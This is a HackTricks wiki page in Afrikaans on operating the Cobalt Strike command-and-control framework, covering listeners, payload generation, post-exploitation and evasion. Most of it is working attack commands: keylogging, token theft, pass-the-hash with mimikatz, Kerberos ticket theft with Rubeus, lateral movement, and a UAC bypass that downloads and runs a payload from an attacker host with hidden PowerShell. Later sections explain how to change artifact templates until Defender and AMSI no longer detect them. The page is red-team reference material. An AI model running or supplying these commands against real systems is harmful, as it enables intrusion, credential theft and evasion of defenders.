# Cobalt Strike

{{#include ../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="listeners"></span>Luisteraars

### <span class="translation-source-anchor" id="c2-listeners"></span>C2-luisteraars

`Cobalt Strike -> Listeners -> Add/Edit` dan kan jy kies waar om te luister, watter soort beacon om te gebruik (http, dns, smb...) en meer.

### <span class="translation-source-anchor" id="peer2peer-listeners"></span>Peer2Peer-luisteraars

Die beacons van hierdie luisteraars hoef nie direk met die C2 te kommunikeer nie; hulle kan via ander beacons daarmee kommunikeer.

`Cobalt Strike -> Listeners -> Add/Edit` dan moet jy die TCP- of SMB-beacons kies

* Die **TCP-beacon sal 'n luisteraar op die gekose poort instel**. Om aan 'n TCP-beacon te koppel, gebruik die opdrag `connect <ip> <port>` vanaf 'n ander beacon
* Die **SMB-beacon sal op 'n pipenaam met die gekose naam luister**. Om aan 'n SMB-beacon te koppel, moet jy die opdrag `link [target] [pipe]` gebruik.

### <span class="translation-source-anchor" id="generate--host-payloads"></span>Genereer en huisves payloads

#### <span class="translation-source-anchor" id="generate-payloads-in-files"></span>Genereer payloads in lêers

`Attacks -> Packages ->`

* **`HTMLApplication`** vir HTA-lêers
* **`MS Office Macro`** vir 'n Office-dokument met 'n makro
* **`Windows Executable`** vir 'n .exe, .dll of diens-.exe
* **`Windows Executable (S)`** vir 'n **stageless** .exe, .dll of diens-.exe (stageless is beter as staged, met minder IoCs)

#### <span class="translation-source-anchor" id="generate--host-payloads-1"></span>Genereer en huisves payloads

`Attacks -> Web Drive-by -> Scripted Web Delivery (S)` Dit sal 'n script/uitvoerbare lêer genereer om die beacon vanaf Cobalt Strike af te laai in formate soos: bitsadmin, exe, powershell en python

#### <span class="translation-source-anchor" id="host-payloads"></span>Huisves payloads

As jy reeds die lêer het wat jy op 'n webbediener wil huisves, gaan bloot na `Attacks -> Web Drive-by -> Host File` en kies die lêer om te huisves en die webbedienerkonfigurasie.

### <span class="translation-source-anchor" id="beacon-options"></span>Beacon-opsies

<details>
<summary>Beacon-opsies en -opdragte</summary>

```bash
# Execute local .NET binary
execute-assembly </path/to/executable.exe>
# Note that to load assemblies larger than 1MB, the 'tasks_max_size' property of the malleable profile needs to be modified.

# Screenshots
printscreen    # Take a single screenshot via PrintScr method
screenshot     # Take a single screenshot
screenwatch    # Take periodic screenshots of desktop
## Go to View -> Screenshots to see them

# keylogger
keylogger [pid] [x86|x64]
## View > Keystrokes to see the keys pressed

# portscan
portscan [pid] [arch] [targets] [ports] [arp|icmp|none] [max connections] # Inject portscan action inside another process
portscan [targets] [ports] [arp|icmp|none] [max connections]

# Powershell
## Import Powershell module
powershell-import C:\path\to\PowerView.ps1
powershell-import /root/Tools/PowerSploit/Privesc/PowerUp.ps1
powershell <just write powershell cmd here> # Uses the highest supported PowerShell version (not OPSEC-friendly)
powerpick <cmdlet> <args> # This creates a sacrificial process specified by spawnto, and injects UnmanagedPowerShell into it for better opsec (not logging)
powerpick Invoke-PrivescAudit | fl
psinject <pid> <arch> <commandlet> <arguments> # This injects UnmanagedPowerShell into the specified process to run the PowerShell cmdlet.


# User impersonation
## Token generation with creds
make_token [DOMAIN\user] [password] #Create token to impersonate a user in the network
ls \\computer_name\c$ # Try to use generated token to access C$ in a computer
rev2self # Stop using token generated with make_token
## The use of make_token generates event 4624: An account was successfully logged on.  This event is very common in a Windows domain, but can be narrowed down by filtering on the Logon Type.  As mentioned above, it uses LOGON32_LOGON_NEW_CREDENTIALS which is type 9.

# UAC Bypass
elevate svc-exe <listener>
elevate uac-token-duplication <listener>
runasadmin uac-cmstplua powershell.exe -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://10.10.5.120:80/b'))"

## Steal token from pid
## Like make_token but stealing the token from a process
steal_token [pid] # Also, this is useful for network actions, not local actions
## From the API documentation we know that this logon type "allows the caller to clone its current token". This is why the Beacon output says Impersonated <current_username> - it's impersonating our own cloned token.
ls \\computer_name\c$ # Try to use generated token to access C$ in a computer
rev2self # Stop using token from steal_token

## Launch process with nwe credentials
spawnas [domain\username] [password] [listener] #Do it from a directory with read access like: cd C:\
## Like make_token, this will generate Windows event 4624: An account was successfully logged on but with a logon type of 2 (LOGON32_LOGON_INTERACTIVE).  It will detail the calling user (TargetUserName) and the impersonated user (TargetOutboundUserName).

## Inject into process
inject [pid] [x64|x86] [listener]
## From an OpSec point of view: Don't perform cross-platform injection unless you really have to (e.g. x86 -> x64 or x64 -> x86).

## Pass the hash
## This modification process requires patching of LSASS memory which is a high-risk action, requires local admin privileges and not all that viable if Protected Process Light (PPL) is enabled.
pth [pid] [arch] [DOMAIN\user] [NTLM hash]
pth [DOMAIN\user] [NTLM hash]

## Pass the hash through mimikatz
mimikatz sekurlsa::pth /user:<username> /domain:<DOMAIN> /ntlm:<NTLM HASH> /run:"powershell -w hidden"
## Without /run, Mimikatz spawns cmd.exe; an interactive desktop user may see the shell (SYSTEM sessions are not normally visible)
steal_token <pid> #Steal token from process created by mimikatz

## Pass the ticket
## Request a ticket
execute-assembly /root/Tools/SharpCollection/Seatbelt.exe -group=system
execute-assembly C:\path\Rubeus.exe asktgt /user:<username> /domain:<domain> /aes256:<aes_keys> /nowrap /opsec
## Create a new logon session to use with the new ticket (to not overwrite the compromised one)
make_token <domain>\<username> DummyPass
## Write the ticket on the attacker machine from a PowerShell session and load it
[System.IO.File]::WriteAllBytes("C:\Users\Administrator\Desktop\jkingTGT.kirbi", [System.Convert]::FromBase64String("[...ticket...]"))
kerberos_ticket_use C:\Users\Administrator\Desktop\jkingTGT.kirbi

## Pass the ticket from SYSTEM
## Generate a new process with the ticket
execute-assembly C:\path\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:<AES KEY> /nowrap /opsec /createnetonly:C:\Windows\System32\cmd.exe
## Steal the token from that process
steal_token <pid>

## Extract ticket + Pass the ticket
### List tickets
execute-assembly C:\path\Rubeus.exe triage
### Dump an interesting ticket by LUID
execute-assembly C:\path\Rubeus.exe dump /service:krbtgt /luid:<luid> /nowrap
### Create new logon session, note luid and processid
execute-assembly C:\path\Rubeus.exe createnetonly /program:C:\Windows\System32\cmd.exe
### Insert ticket in generate logon session
execute-assembly C:\path\Rubeus.exe ptt /luid:0x92a8c /ticket:[...base64-ticket...]
### Finally, steal the token from that new process
steal_token <pid>

# Lateral Movement
## If a token was created it will be used
jump [method] [target] [listener]
## Methods:
## psexec                    x86   Use a service to run a Service EXE artifact
## psexec64                  x64   Use a service to run a Service EXE artifact
## psexec_psh                x86   Use a service to run a PowerShell one-liner
## winrm                     x86   Run a PowerShell script via WinRM
## winrm64                   x64   Run a PowerShell script via WinRM
## wmi_msbuild               x64   WMI lateral movement with an MSBuild inline C# task (OPSEC)


remote-exec [method] [target] [command] # remote-exec doesn't return output
## Methods:
## psexec                          Remote execute via Service Control Manager
## winrm                           Remote execute via WinRM (PowerShell)
## wmi                             Remote execute via WMI

## To execute a beacon with wmi (it isn't in the jump command) just upload the beacon and execute it
beacon> upload C:\Payloads\beacon-smb.exe
beacon> remote-exec wmi srv-1 C:\Windows\beacon-smb.exe


# Pass session to Metasploit - Through listener
## On the Metasploit host
msf6 > use exploit/multi/handler
msf6 exploit(multi/handler) > set payload windows/meterpreter/reverse_http
msf6 exploit(multi/handler) > set LHOST eth0
msf6 exploit(multi/handler) > set LPORT 8080
msf6 exploit(multi/handler) > exploit -j

## On cobalt: Listeners > Add and set the Payload to Foreign HTTP. Set the Host to 10.10.5.120, the Port to 8080 and click Save.
beacon> spawn metasploit
## You can only spawn x86 Meterpreter sessions with the foreign listener.

# Pass session to Metasploit - Through shellcode injection
## On metasploit host
msfvenom -p windows/x64/meterpreter_reverse_http LHOST=<IP> LPORT=<PORT> -f raw -o /tmp/msf.bin
## Run msfvenom and prepare the multi/handler listener

## Copy bin file to cobalt strike host
ps
shinject <pid> x64 C:\Payloads\msf.bin #Inject metasploit shellcode in a x64 process

# Pass metasploit session to cobalt strike
## Generate stageless Beacon shellcode: go to Attacks > Packages > Windows Executable (S), select the listener, choose Raw output, and enable the x64 payload.
## Use post/windows/manage/shellcode_inject in metasploit to inject the generated cobalt srike shellcode


# Pivoting
## Open a socks proxy in the teamserver
beacon> socks 1080

# SSH connection
beacon> ssh 10.10.17.12:22 username password
```

</details>

### <span class="translation-source-anchor" id="custom-implants--linux-beacons"></span>Pasgemaakte implants / Linux Beacons

- ’n Pasgemaakte agent hoef slegs met die Cobalt Strike Team Server se HTTP/S-protokol (die verstek-malleable C2-profiel) te kommunikeer om te registreer/aan te meld en take te ontvang. Implementeer dieselfde URI’s/koptekste/metadata-enkripsie wat in die profiel gedefinieer word om die Cobalt Strike-koppelvlak vir taaktoewysing en uitvoer te hergebruik.<sup>[[1]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>
- ’n Aggressor Script (bv. `CustomBeacon.cna`) kan die payload-generering vir die nie-Windows-beacon omhul sodat operateurs die listener kan kies en ELF-payloads direk vanaf die GUI kan skep.
- Voorbeeldtaakhanteringsfunksies vir Linux wat aan die Team Server blootgestel word: `sleep`, `cd`, `pwd`, `shell` (voer arbitrêre opdragte uit), `ls`, `upload`, `download` en `exit`. Dit word gekoppel aan taak-ID’s wat die Team Server verwag, en moet aan die bedienerkant geïmplementeer word om uitvoer in die korrekte formaat terug te stuur.
- BOF-ondersteuning op Linux kan bygevoeg word deur Beacon Object Files binne die proses te laai met [TrustedSec se ELFLoader](https://github.com/trustedsec/ELFLoader) (ondersteun ook BOF’s in Outflank-styl), wat modulêre na-uitbuiting binne die implant se konteks/voorregte laat loop sonder om nuwe prosesse te begin.<sup>[[2]](#references)[[3]](#references)</sup>
  Raadpleeg [Linux BOF-laaierformate en prosesgrense](../linux-hardening/post-exploitation/linux-fileless-execution.md#linux-bof-loader-formats-and-process-boundaries) vir voorbehoude oor Linux-laaierformate en prosesgrense, met ’n aparte voorbeeld van BOF-taaktoewysing.
- Sluit ’n SOCKS-hanteerder in die pasgemaakte beacon in om dieselfde pivot-vermoë as Windows Beacons te behou: wanneer die operateur `socks <port>` uitvoer, moet die implant ’n plaaslike instaanbediener oopmaak om die operateur se nutsgoed deur die gekompromitteerde Linux-gasheer na interne netwerke te roeteer.

## Opsec

### Execute-Assembly

Die **`execute-assembly`** gebruik ’n **opofferingsproses** en afgeleë proses-inspuiting om die aangeduide program uit te voer. Dit is baie opvallend, want om in ’n proses in te spuit, word sekere Win-API’s gebruik wat elke EDR nagaan. Daar is egter ’n paar pasgemaakte nutsgoed wat gebruik kan word om iets in dieselfde proses te laai:

- [https://github.com/anthemtotheego/InlineExecute-Assembly](https://github.com/anthemtotheego/InlineExecute-Assembly)
- [https://github.com/kyleavery/inject-assembly](https://github.com/kyleavery/inject-assembly)
- In Cobalt Strike kan jy ook BOF (Beacon Object Files) gebruik: [https://github.com/CCob/BOF.NET](https://github.com/CCob/BOF.NET)

Die Aggressor Script `https://github.com/outflanknl/HelpColor` skep die `helpx`-opdrag in Cobalt Strike, wat kleure by opdragte voeg om aan te dui of dit BOF’s (groen), Fork&Run (geel) en soortgelyke tegnieke is, of ProcessExecution, inspuiting en soortgelyke tegnieke (rooi). Dit help om te weet watter opdragte meer onopvallend is.

### <span class="translation-source-anchor" id="modern-in-process-post-execution"></span>Moderne na-uitvoering binne die proses

Onlangse weergawes voeg twee alternatiewe by wanneer ’n klassieke COFF BOF te beperk is:

- **Beacon Interpreter** stel C op die Team Server saam tot intermediêre greepkode en voer dit uit in ’n VM wat in Beacon ingebed is. Die greepkode bly data eerder as inheemse uitvoerbare kode, en vermy dus die ekstra uitvoerbare geheuetoekenning en die toestemmingsverskuiwing van RW na RX wat gewoonlik nodig is om ’n BOF te laai. Skripte kan die Beacon API invoer en BOF-styl-prototipes vir Dynamic Function Resolution (DFR) verklaar.
- **BOF-PE** laai ’n volledige EXE of DLL in die huidige Beacon. Hierdie formaat ondersteun normale PE-invoere, uitsonderingshantering, ryker C++ en eksterne biblioteke, terwyl die Beacon API behoue bly. Dit is swaarder as ’n klein COFF BOF, dus moet jy dit slegs kies wanneer die bykomende looptydomgewing nuttig is.

```bash
# Compile a C script on the Team Server and execute its bytecode
beacon-interpreter /path/to/script.c

# Execute a BOF-PE in the current Beacon
inline-execute-pe /path/to/tool.x64.exe
```

Hierdie meganismes verminder seine wat met die loader verband hou, nie die telemetrie wat deur die script se handelinge of Windows API-oproepe gegenereer word nie.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="act-as-the-user"></span>Tree op as die gebruiker

Jy kan gebeurtenisse soos `Seatbelt.exe LogonEvents ExplicitLogonEvents PoweredOnEvents` nagaan:

- Security EID 4624 - Gaan al die interaktiewe aanmeldings na om die gewone werksure te bepaal.
- System EID 12,13 - Gaan die frekwensie van afskakelings/opstarts/slaap na.
- Security EID 4624/4625 - Gaan inkomende geldige/ongeldige NTLM-pogings na.
- Security EID 4648 - Hierdie gebeurtenis word geskep wanneer wagwoorde in gewone teks gebruik word om aan te meld. As ’n proses dit gegenereer het, kan die binêre lêer moontlik die wagwoorde in gewone teks in ’n konfigurasielêer of binne die kode bevat.

Wanneer jy `jump` vanaf Cobalt Strike gebruik, is dit beter om die `wmi_msbuild`-metode te gebruik sodat die nuwe proses meer legitiem lyk.

### <span class="translation-source-anchor" id="use-computer-accounts"></span>Gebruik rekenaarrekeninge

Dit is algemeen dat verdedigers nagaan vir vreemde gedrag wat deur gebruikers gegenereer word en **diensrekeninge en rekenaarrekeninge soos `*$` van hul monitering uitsluit**. Jy kan hierdie rekeninge gebruik om laterale beweging of voorregverhoging uit te voer.

### <span class="translation-source-anchor" id="use-stageless-payloads"></span>Gebruik stageless payloads

Stageless payloads is minder opvallend as staged payloads omdat hulle nie ’n tweede stage van die C2-bediener hoef af te laai nie. Dit beteken dat hulle ná die aanvanklike verbinding geen netwerkverkeer genereer nie, wat dit minder waarskynlik maak dat netwerkgebaseerde verdediging hulle sal opspoor.

### <span class="translation-source-anchor" id="tokens--token-store"></span>Tokens en tokenbewaarplek

Wees versigtig wanneer jy tokens steel of genereer, want ’n EDR kan draadtokens opsom en ’n **token opspoor wat aan ’n ander gebruiker behoort** of selfs aan SYSTEM binne die proses.

Dit laat jou toe om tokens **per beacon** te stoor, sodat dit nie nodig is om dieselfde token oor en oor te steel nie. Dit is nuttig vir laterale beweging of wanneer jy ’n gesteelde token verskeie kere moet gebruik:

- `token-store steal <pid>`
- `token-store steal-and-use <pid>`
- token-store show
- `token-store use <id>`
- `token-store remove <id>`
- token-store remove-all

Wanneer jy lateraal beweeg, is dit gewoonlik beter om **’n token te steel as om ’n nuwe een te genereer** of ’n pass the hash-aanval uit te voer.

### Guardrails

Cobalt Strike het ’n funksie genaamd **Guardrails** wat help om die gebruik van sekere opdragte of handelinge te voorkom wat deur verdedigers opgespoor kan word. Guardrails kan ingestel word om spesifieke opdragte te blokkeer, soos `make_token`, `jump`, `remote-exec` en ander wat algemeen vir laterale beweging of voorregverhoging gebruik word.

Daarbenewens bevat die bewaarplek [https://github.com/Arvanaghi/CheckPlease/wiki/System-Related-Checks](https://github.com/Arvanaghi/CheckPlease/wiki/System-Related-Checks) ook ’n paar kontroles en idees wat jy kan oorweeg voordat jy ’n payload uitvoer.

### <span class="translation-source-anchor" id="tickets-encryption"></span>Kaartjie-enkripsie

Wees in ’n AD versigtig met die enkripsie van die kaartjies. By verstek sal sommige nutsgoed RC4-enkripsie vir Kerberos-kaartjies gebruik, wat minder veilig as AES-enkripsie is, en by verstek sal bygewerkte omgewings AES gebruik. Verdedigers wat vir swak enkripsiealgoritmes monitor, kan dit opspoor.

### <span class="translation-source-anchor" id="avoid-defaults"></span>Vermy verstekwaardes

Wanneer jy Cobalt Strike gebruik, sal die SMB-pipes by verstek die naam `msagent_####` en `"status_####` hê. Verander daardie name. Jy kan die name van bestaande pipes in Cobalt Strike nagaan met die opdrag: `ls \\.\pipe\`

Daarbenewens word ’n pipe genaamd `\\.\pipe\postex_ssh_####` met SSH-sessies geskep. Verander dit met `set ssh_pipename "<new_name>";`.

Ook kan die pipes `\\.\pipe\postex_####` in ’n post-ex-uitbuitingsaanval verander word met `set pipename "<new_name>"`.

In Cobalt Strike-profiele kan jy ook dinge soos die volgende verander:

- Vermy die gebruik van `rwx`
- Hoe die prosesinspuitingsgedrag werk (watter API’s gebruik sal word) in die `process-inject {...}`-blok
- Hoe die "fork and run" werk in die `post-ex {…}`-blok
- Die slaaptyd
- Die maksimum grootte van binêre lêers wat in die geheue gelaai moet word
- Die geheuevoetspoor en DLL-inhoud met die `stage {...}`-blok
- Die netwerkverkeer

### <span class="translation-source-anchor" id="sleepmask-and-beacongate"></span>Sleepmask en BeaconGate

’n Sleepmask transformeer Beacon en sy nagespoorde heap-toekennings terwyl dit dormant is, en herstel hulle dan vir taakuitvoering. Huidige vrystellings bied ’n ontwykende verstekinstelling, maar pasgemaakte Sleepmask BOF’s bly nuttig wanneer die geheue-uitleg, geheuetoekenning of oproepstapelvereistes verskil. Vanaf weergawe 4.13 vervals die verstek-Sleepmask ook die terugkeeradres vir API’s wat deur BeaconGate geproxy word.<sup>[[8]](#references)</sup>

**BeaconGate** brei hierdie ontwerp verder as `Sleep` uit: geselekteerde WinAPI-oproepe word as `FUNCTION_CALL`-strukture voorgestel en na die Sleepmask BOF aangestuur, wat Beacon kan masker terwyl die oproep uitgevoer word. Die profiel kan ’n groep (`Comms`, `Core`, `Cleanup` of `All`) of slegs individuele API’s deur ’n poort stuur:<sup>[[9]](#references)</sup>

```text
stage {
    set sleep_mask "true";
    set syscall_method "Indirect";

    beacon_gate {
        VirtualAlloc;       # Routed through BeaconGate
        VirtualAllocEx;
        InternetConnectA;
    }
}
```

Vir ’n API wat onder `beacon_gate` gelys word, geniet die gate voorrang bo `syscall_method`; API’s wat nie gelys word nie, kan steeds die ingestelde syscall-metode gebruik. `beacon_gate disable` en `beacon_gate enable` skakel die funksie tydens looptyd af en aan. Moenie `All` blindelings aktiveer nie: opdragte soos `ps` roep `OpenProcess`/`CloseHandle` herhaaldelik aan en kan ’n CPU-piek veroorsaak wanneer elke oproep Beacon masker en die masker verwyder. Sleepmask-VS verskaf nagebootste Beacon-/Sleepmask-toestand om pasgemaakte gates te ontfout sonder om hulle herhaaldelik deur ’n lewendige implantaat te toets.<sup>[[9]](#references)</sup>

### <span class="translation-source-anchor" id="noisy-proc-injections"></span>Lawaaierige proc-inspuitings

Wanneer kode in ’n proses ingespuit word, is dit gewoonlik baie raserig, omdat **geen gewone proses hierdie handeling gewoonlik uitvoer nie en omdat daar baie min maniere is om dit te doen**. Daarom kan dit deur gedragsgebaseerde opsporingstelsels opgespoor word. Boonop kan dit ook opgespoor word deur EDR’s wat die netwerk skandeer vir **threads wat kode bevat wat nie op die skyf is nie** (hoewel prosesse soos blaaiers wat JIT gebruik, dit dikwels doen). Voorbeeld: [https://gist.github.com/jaredcatkinson/23905d34537ce4b5b1818c3e6405c1d2](https://gist.github.com/jaredcatkinson/23905d34537ce4b5b1818c3e6405c1d2)

### <span class="translation-source-anchor" id="spawnas--pid-and-ppid-relationships"></span>Spawnas | PID- en PPID-verhoudings

Wanneer ’n nuwe proses geskep word, is dit belangrik om ’n **gewone ouer-kind-verhouding** tussen prosesse te handhaaf om opsporing te vermy. As svchost.exec iexplorer.exe uitvoer, sal dit verdag lyk, aangesien svchost.exe in ’n gewone Windows-omgewing nie ’n ouer van iexplorer.exe is nie.

Wanneer ’n nuwe beacon in Cobalt Strike geskep word, word ’n proses wat **`rundll32.exe`** gebruik, by verstek geskep om die nuwe listener te laat loop. Dit is nie baie skelm nie en kan maklik deur EDR’s opgespoor word. Boonop word `rundll32.exe` sonder enige argumente uitgevoer, wat dit selfs meer verdag maak.

Met die volgende Cobalt Strike-opdrag kan jy ’n ander proses spesifiseer om die nuwe beacon te skep, sodat dit moeiliker opgespoor kan word:

```bash
spawnto x86 svchost.exe
```

Jy kan hierdie instelling **`spawnto_x86` en `spawnto_x64`** ook in ’n profiel verander.

### <span class="translation-source-anchor" id="proxying-attackers-traffic"></span>Aanvaloors verkeer deur ’n instaanbediener

Aanvallers sal soms gereedskap plaaslik moet kan uitvoer, selfs op Linux-masjiene, en die slagoffers se verkeer na die gereedskap moet laat gaan (bv. NTLM-relay).

Boonop is dit soms meer sluipend vir die aanvaller om vir ’n pass-the.hash- of pass-the-ticket-aanval **hierdie hash of kaartjie plaaslik in sy eie LSASS-proses te voeg** en dan daarvandaan lateraal te beweeg, eerder as om ’n LSASS-proses op ’n slagoffermasjien te wysig.

Jy moet egter **versigtig wees met die gegenereerde verkeer**, aangesien jy dalk ongewone verkeer (Kerberos?) vanaf jou agterdeurproses stuur. Hiervoor kan jy na ’n blaaierproses lateraal beweeg (hoewel jy gevang kan word terwyl jy in ’n proses inspuit, so oorweeg ’n sluipende manier om dit te doen).


### <span class="translation-source-anchor" id="avoiding-avs"></span>Ontduiking van AV’s

#### <span class="translation-source-anchor" id="avamsietw-bypass"></span>AV/AMSI/ETW-omseiling

Kyk na die bladsy:


{{#ref}}
av-bypass.md
{{#endref}}


#### Artifact Kit

Gewoonlik kan jy in `/opt/cobaltstrike/artifact-kit` die kode en voorafgekompileerde sjablone (in `/src-common`) vind van die loonvragte wat cobalt strike gaan gebruik om die binêre beacons te genereer.

Deur [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck) met die gegenereerde agterdeur (of net met die gekompileerde sjabloon) te gebruik, kan jy vind wat veroorsaak dat Defender ’n waarskuwing aktiveer. Dit is gewoonlik ’n string. Daarom kan jy eenvoudig die kode wat die agterdeur genereer, wysig sodat daardie string nie in die finale binêre lêer voorkom nie.

Nadat jy die kode gewysig het, voer `./build.sh` vanuit dieselfde gids uit en kopieer die `dist-pipe/`-gids na die Windows-kliënt in `C:\Tools\cobaltstrike\ArtifactKit`.

```
pscp -r root@kali:/opt/cobaltstrike/artifact-kit/dist-pipe .
```

Moenie vergeet om die aggressive script `dist-pipe\artifact.cna` te laai om aan te dui dat Cobalt Strike die hulpbronne van die skyf moet gebruik wat ons wil hê, en nie dié wat gelaai is nie.

#### <span class="translation-source-anchor" id="resource-kit"></span>Hulpbronstel

Die ResourceKit-lêergids bevat die sjablone vir Cobalt Strike se scriptgebaseerde loonvragte, insluitend PowerShell, VBA en HTA.

Deur [ThreatCheck](https://github.com/rasta-mouse/ThreatCheck) saam met die sjablone te gebruik, kan jy vasstel waarvan Defender (AMSI in hierdie geval) nie hou nie en dit wysig:

```
.\ThreatCheck.exe -e AMSI -f .\cobaltstrike\ResourceKit\template.x64.ps1
```

Deur die bespeurde reëls te wysig, kan ’n mens ’n sjabloon genereer wat nie opgespoor sal word nie.

Moenie vergeet om die aggressiewe script `ResourceKit\resources.cna` te laai om vir Cobalt Strike aan te dui dat dit die hulpbronne van die skyf moet gebruik wat ons wil hê, en nie die hulpbronne wat reeds gelaai is nie.

#### <span class="translation-source-anchor" id="function-hooks--syscall"></span>Funksiehake | Syscall

Funksiehaking is ’n baie algemene metode wat EDR’s gebruik om kwaadwillige aktiwiteit op te spoor. Cobalt Strike laat jou toe om hierdie hake te omseil deur **syscalls** in plaas van die standaard Windows API-aanroepe te gebruik met die **`None`**-konfigurasie, of deur die `Nt*`-weergawe van ’n funksie met die **`Direct`**-instelling te gebruik, of deur bloot oor die `Nt*`-funksie te spring met die **`Indirect`**-opsie in die malleable-profiel. Afhangend van die stelsel, kan een opsie meer stealthy as ’n ander wees.

Dit kan in die profiel gestel word of met die opdrag **`syscall-method`**

 Dit kan egter ook opvallend wees.

Een opsie wat Cobalt Strike bied om funksiehake te omseil, is om daardie hake te verwyder met: [**unhook-bof**](https://github.com/Cobalt-Strike/unhook-bof).

Jy kan ook nagaan watter funksies gehaak is met [**https://github.com/Mr-Un1k0d3r/EDRs**](https://github.com/Mr-Un1k0d3r/EDRs) of [**https://github.com/matterpreter/OffensiveCSharp/tree/master/HookDetector**](https://github.com/matterpreter/OffensiveCSharp/tree/master/HookDetector)




<details>
<summary>Verskeie Cobalt Strike-opdragte</summary>

```bash
cd C:\Tools\neo4j\bin
neo4j.bat console
http://localhost:7474/ --> Change password
execute-assembly C:\Tools\SharpHound3\SharpHound3\bin\Debug\SharpHound.exe -c All -d DOMAIN.LOCAL



# Change powershell
C:\Tools\cobaltstrike\ResourceKit
template.x64.ps1
# Change $var_code -> $polop
# $x --> $ar
cobalt strike --> script manager --> Load --> Cargar C:\Tools\cobaltstrike\ResourceKit\resources.cna

#artifact kit
cd  C:\Tools\cobaltstrike\ArtifactKit
pscp -r root@kali:/opt/cobaltstrike/artifact-kit/dist-pipe .


```

</details>



## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Cobalt Strike Linux Beacon (pasgemaakte implant-PoC)](https://github.com/EricEsquivel/CobaltStrike-Linux-Beacon)
- [2] [TrustedSec ELFLoader en Linux BOFs](https://github.com/trustedsec/ELFLoader)
- [3] [Outflank nix BOF-sjabloon](https://github.com/outflanknl/nix_bof_template)
- [4] [Unit42-ontleding van Cobalt Strike-metadata-enkripsie](https://unit42.paloaltonetworks.com/cobalt-strike-metadata-encryption-decryption/)
- [5] [SANS ISC-dagboek oor Cobalt Strike-verkeer](https://isc.sans.edu/diary/27968)
- [6] [cs-decrypt-metadata-py](https://blog.didierstevens.com/2021/10/22/new-tool-cs-decrypt-metadata-py/)
- [7] [SentinelOne CobaltStrikeParser](https://github.com/Sentinel-One/CobaltStrikeParser)
- [8] [Cobalt Strike 4.13: Verlore in vertaling](https://www.cobaltstrike.com/blog/cobalt-strike-413-lost-in-translation)
- [9] [Cobalt Strike 4.10: Deur die BeaconGate](https://www.cobaltstrike.com/blog/cobalt-strike-410-through-the-beacongate?p=6046)
{{#include ../banners/hacktricks-training.md}}
